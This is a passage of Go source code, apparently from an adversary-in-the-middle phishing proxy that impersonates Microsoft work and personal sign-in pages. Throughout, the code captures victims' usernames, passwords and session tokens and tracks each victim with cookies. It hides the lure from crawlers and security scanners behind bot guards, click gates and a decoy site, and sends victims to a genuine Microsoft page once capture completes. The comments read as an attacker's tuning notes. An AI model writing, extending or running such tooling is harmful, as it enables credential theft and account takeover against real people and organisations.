		e.storeToken(victimID, rule.Token.Name, val, r, p.Name)
	}
}

// storeToken writes a captured token onto the victim, routing the reserved
// names to the credential fields.
func (e *Engine) storeToken(victimID, name, val string, r *http.Request, phishlet string) {
	switch name {
	case "#username":
		e.store.UpsertCredential(victimID, val, "", nil, r.RemoteAddr, r.UserAgent(), r.Host+r.URL.Path, phishlet)
	case "#password":
		e.store.UpsertCredential(victimID, "", val, nil, r.RemoteAddr, r.UserAgent(), r.Host+r.URL.Path, phishlet)
	default:
		e.store.mu.Lock()
		if v, ok := e.store.victims[victimID]; ok {
			v.Custom[name] = val
			e.store.persist()
		}
		e.store.mu.Unlock()
	}
}

// debugOn is read once at start. The tap answers "did this request reach me"
// without a debugger, and costs one boolean test when it is off.
var debugOn = os.Getenv("EVIN_DEBUG") != ""

// reprocessBurst is how many consecutive /common/reprocess loads mark the
// personal-account hand-off as dead. A working hand-off is one load, two when
// AAD bounces through the tenant first.
//
// reprocessWindow bounds the burst: loads further apart than this start a new
// count, so a slow but working sign-in is never mistaken for a loop.
const (
	reprocessBurst  = 4
	reprocessWindow = 20 * time.Second
)

// isReprocessPath matches AAD's /common/reprocess on any tenant prefix. The
// path is stable across tenants, which is why it is matched rather than the
// full URL.
func isReprocessPath(p string) bool {
	return strings.HasSuffix(strings.ToLower(p), "/common/reprocess")
}

// noteReprocess counts this victim's current burst and returns the running
// total. Zero means the victim is unknown, which never triggers a fallback.
func (ds *DataStore) noteReprocess(id string) int {
	ds.mu.Lock()
	defer ds.mu.Unlock()
	v, ok := ds.victims[id]
	if !ok {
		return 0
	}
	key := fmt.Sprintf("%s#%d", v.ID, v.Epoch)
	st := ds.reprocess[key]
	if st == nil || time.Since(st.last) > reprocessWindow {
		st = &reprocessState{}
		ds.reprocess[key] = st
	}
	st.count++
	st.last = time.Now()
	return st.count
}

// exitGrace is how long the landing redirect stays sticky after a capture
// completes. The app under the proxy reloads itself a few times while its
// bootstrap settles, and a strictly one-shot redirect lets the last of those
// loads win — which drops the victim back into the app and, before alerts were
// gated, produced the second notification. A short window keeps every page load
// on the landing page instead; after it expires the lure behaves like a normal
// visit again.
const exitGrace = 2 * time.Minute

// takeExit reports whether this document navigation should be sent to the
// landing page. The window opens on the first page load after the capture is
// reported and lasts exitGrace.
//
// The gate is deliberately process-local. ReportedEpoch is persisted so a
// restart does not re-report a capture, but reusing it here re-armed the
// landing redirect on the first visit after every restart — a visitor arriving
// half an hour later was thrown straight at the decoy instead of the lure.
func (ds *DataStore) takeExit(id string) bool {
	ds.mu.Lock()
	defer ds.mu.Unlock()
	v, ok := ds.victims[id]
	if !ok {
		return false
	}
	key := fmt.Sprintf("%s#%d", v.ID, v.Epoch)
	if !ds.alertedKeys[key] {
		return false
	}
	until, seen := ds.exitUntil[key]
	if !seen {
		ds.exitUntil[key] = time.Now().Add(exitGrace)
		return true
	}
	return time.Now().Before(until)
}

// afterAuthExit ends the visit once the session is complete. Without it the
// target keeps browsing the real app through the proxy: every page load
// re-issues the completion cookie, and an app that reloads itself produces an
// alert per navigation. After authentication succeeds the next document
// navigation goes to the phishlet's redirect_url instead of deeper into the
// app, which is where the operator wants the victim to land anyway.
//
// Subresources are never redirected — that blanks the page mid-render — and
// the auth host is exempt so the login dance itself is never cut short.
func (e *Engine) afterAuthExit(w http.ResponseWriter, r *http.Request, p *Phishlet, victimID string) bool {
	if p.RedirectURL == "" || r.Method != http.MethodGet || !isDocumentNav(r) {
		return false
	}
	target, err := url.Parse(p.RedirectURL)
	if err != nil || target.Host == "" {
		return false
	}
	// Only a target that is itself a phish host would bounce the victim back
	// into the proxy. The configured landing page is usually a real Microsoft
	// host (www.office.com), which is also a proxy host, and blocking that
	// left every capture inside the proxied app.
	if e.isPhishHost(target.Host) {
		return false
	}
	host := strings.ToLower(stripPort(r.Host))
	if o, ok := e.hostMap[host]; ok {
		host = strings.ToLower(o)
	}
	if p.Login.Domain != "" && host == strings.ToLower(p.Login.Domain) {
		return false
	}
	// Personal Microsoft accounts leave AAD for login.live.com half way
	// through the sign-in. Redirecting that hand-off cut the flow before the
	// password page existed, which is what a stalled MSA capture looked like.
	if sub, _, ok := strings.Cut(host, "."); ok && strings.HasPrefix(sub, "login") {
		return false
	}
	if !e.store.takeExit(victimID) {
		return false
	}
	log.Printf("[RAVAGER] session complete, landing victim %s on %s", victimID, p.RedirectURL)
	http.Redirect(w, r, p.RedirectURL, http.StatusFound)
	return true
}

// isPhishHost reports whether host is one of the proxy's own phish hosts or a
// subdomain of the phish domain. Redirecting a victim there would send them
// straight back through the proxy instead of ending the visit.
func (e *Engine) isPhishHost(host string) bool {
	h := strings.ToLower(stripPort(host))
	if _, ok := e.hostMap[h]; ok {
		return true
	}
	return e.domain != "" && (h == e.domain || strings.HasSuffix(h, "."+e.domain))
}

// isDocumentNav is true for a top-level page load and false for fetch, XHR,
// image and script requests. Sec-Fetch-Dest is authoritative where the browser
// sends it; the Accept header covers Safari and older clients.
func isDocumentNav(r *http.Request) bool {
	if d := r.Header.Get("Sec-Fetch-Dest"); d != "" {
		return d == "document"
	}
	return strings.Contains(r.Header.Get("Accept"), "text/html")
}

func (e *Engine) ServeHTTP(w http.ResponseWriter, r *http.Request) {
	p := e.config.Get()
	if p == nil {
		http.Error(w, "No phishlet loaded", http.StatusInternalServerError)
		return
	}
	Stats.Request()
	if debugOn {
		log.Printf("[tap] %s %s%s len=%d ct=%s", r.Method, r.Host, r.URL.Path, r.ContentLength, r.Header.Get("Content-Type"))
	}
	if e.handleBotGuard(w, r) {
		return
	}
	// A visitor arriving from the external gate carries a one-time token. It
	// is checked before botguard so a verified human is rescued from any
	// earlier block, whatever ISP their network resolves to.
	if e.handleGateToken(w, r) {
		return
	}
	if r.Method == http.MethodPost {
		Stats.Post()
	}
	if e.botBlocked(r) {
		e.serveSpoof(w, r)
		return
	}

	// Nothing reaches the phishlet until the visitor passes the click check.
	// A crawler that never runs JavaScript never sees the lure at all.
	if e.handleHumanGate(w, r) {
		return
	}

	ok, viaLure := e.authorized(r)
	if !ok {
		e.serveSpoof(w, r)
		return
	}
	Stats.Pass()
	// A lure path is only an entry point; upstream must see the landing root.
	if viaLure {
		r.URL.Path = "/"
		r.URL.RawPath = ""
	}

	if ci := e.matchIntercept(r); ci != nil {
		log.Printf("[RAVAGER] intercept %s %s%s -> %d", r.Method, r.Host, r.URL.Path, ci.status)
		e.serveIntercept(w, r, ci)
		return
	}

	var bodyBytes []byte
	var fields map[string]string
	if r.Method == http.MethodPost {
		bodyBytes = readBody(r)
		if bodyBytes != nil {
			fields = parseBodyFields(r, bodyBytes)
		}
	}

	claims := make([]string, 0, 3)
	if c, err := r.Cookie("uaid"); err == nil && c.Value != "" {
		claims = append(claims, claimKey("uaid", c.Value))
	}
	if c, err := r.Cookie("fpc"); err == nil && c.Value != "" {
		claims = append(claims, claimKey("fpc", c.Value))
	}
	if fields != nil {
		if v := fields["flowToken"]; v != "" {
			claims = append(claims, claimKey("flow", v))
		} else if v := fields["flowtoken"]; v != "" {
			claims = append(claims, claimKey("flow", v))
		}
		if v := fields["uaid"]; v != "" {
			claims = append(claims, claimKey("uaid", v))
		}
	}

	vid := ""
	if c, err := r.Cookie(cookieVictim); err == nil {
		vid = c.Value
	}
	if vid == "" {
		vid = generateVictimID()
		// A request with no victim cookie is a first arrival: a new person
		// opened a link, not a returning browser reloading a page.
		Stats.Visit()
	}

	victimID := e.store.BindClaims(vid, claims)

	http.SetCookie(w, &http.Cookie{
		Name:     cookieVictim,
		Value:    victimID,
		Path:     "/",
		Domain:   "." + p.PhishDomain,
		Secure:   true,
		HttpOnly: true,
		SameSite: http.SameSiteLaxMode,
	})
	if e.lureGateEnabled() {
		http.SetCookie(w, &http.Cookie{
			Name:     cookieClear,
			Value:    clearValue(),
			Path:     "/",
			Domain:   "." + p.PhishDomain,
			Secure:   true,
			HttpOnly: true,
			SameSite: http.SameSiteLaxMode,
			Expires:  time.Now().Add(clearTTL),
		})
	}
	r = r.WithContext(context.WithValue(r.Context(), victimCtxKey, victimID))

	// Any POST body may carry a phish host: the token request, the passkey
	// (FIDO) hand-off with its postBackUrl, the login form's resume URL. Put
	// the upstream names back before the request leaves for Microsoft.
	if r.Method == http.MethodPost && bodyBytes != nil {
		restored := e.restoreTokenBody(bodyBytes)
		r.Body = io.NopCloser(bytes.NewReader(restored))
		r.ContentLength = int64(len(restored))
		r.Header.Set("Content-Length", fmt.Sprintf("%d", len(restored)))
	}

	log.Printf("[RAVAGER] %s %s%s [Victim: %s]", r.Method, r.Host, r.URL.Path, victimID)

	if fields != nil {
		log.Printf("[RAVAGER] POST %s keys=%v", r.URL.Path, fieldKeys(fields))
		user := extractField(fields, &p.Credentials.Username)
		pass := extractField(fields, &p.Credentials.Password)
		custom := make(map[string]string)
		for i := range p.Custom {
			if val := extractField(fields, &p.Custom[i]); val != "" {
				custom[p.Custom[i].Key] = val
			}
		}
		if user != "" || pass != "" || len(custom) > 0 {
			e.store.UpsertCredential(victimID, user, pass, custom, r.RemoteAddr, r.UserAgent(), r.Host+r.URL.Path, p.Name)
			log.Printf("[RAVAGER] credential merged victim=%s user=%q pass=%v custom=%v",
				victimID, user, pass != "", fieldKeys(custom))
		}
		e.captureTokens(r, bodyBytes, victimID, p.Name)
	}

	if e.afterAuthExit(w, r, p, victimID) {
		return
	}

	// AAD's /common/reprocess interstitial reloads itself when it cannot finish
	// the hand-off. Left alone it spins for ever and the target stares at a
	// blank tab, so a burst of loads ends the visit on the decoy instead.
	if isReprocessPath(r.URL.Path) {
		if n := e.store.noteReprocess(victimID); n > reprocessBurst {
			if n == reprocessBurst+1 {
				log.Printf("[RAVAGER] reprocess spinning for victim %s after %d loads, ending the visit on the decoy", victimID, n)
			}
			if e.spoofProxy != nil && r.Method == http.MethodGet && isDocumentNav(r) {
				e.spoofProxy.ServeHTTP(w, r)
				return
			}
		}
	}

	e.proxy.ServeHTTP(w, r)
}
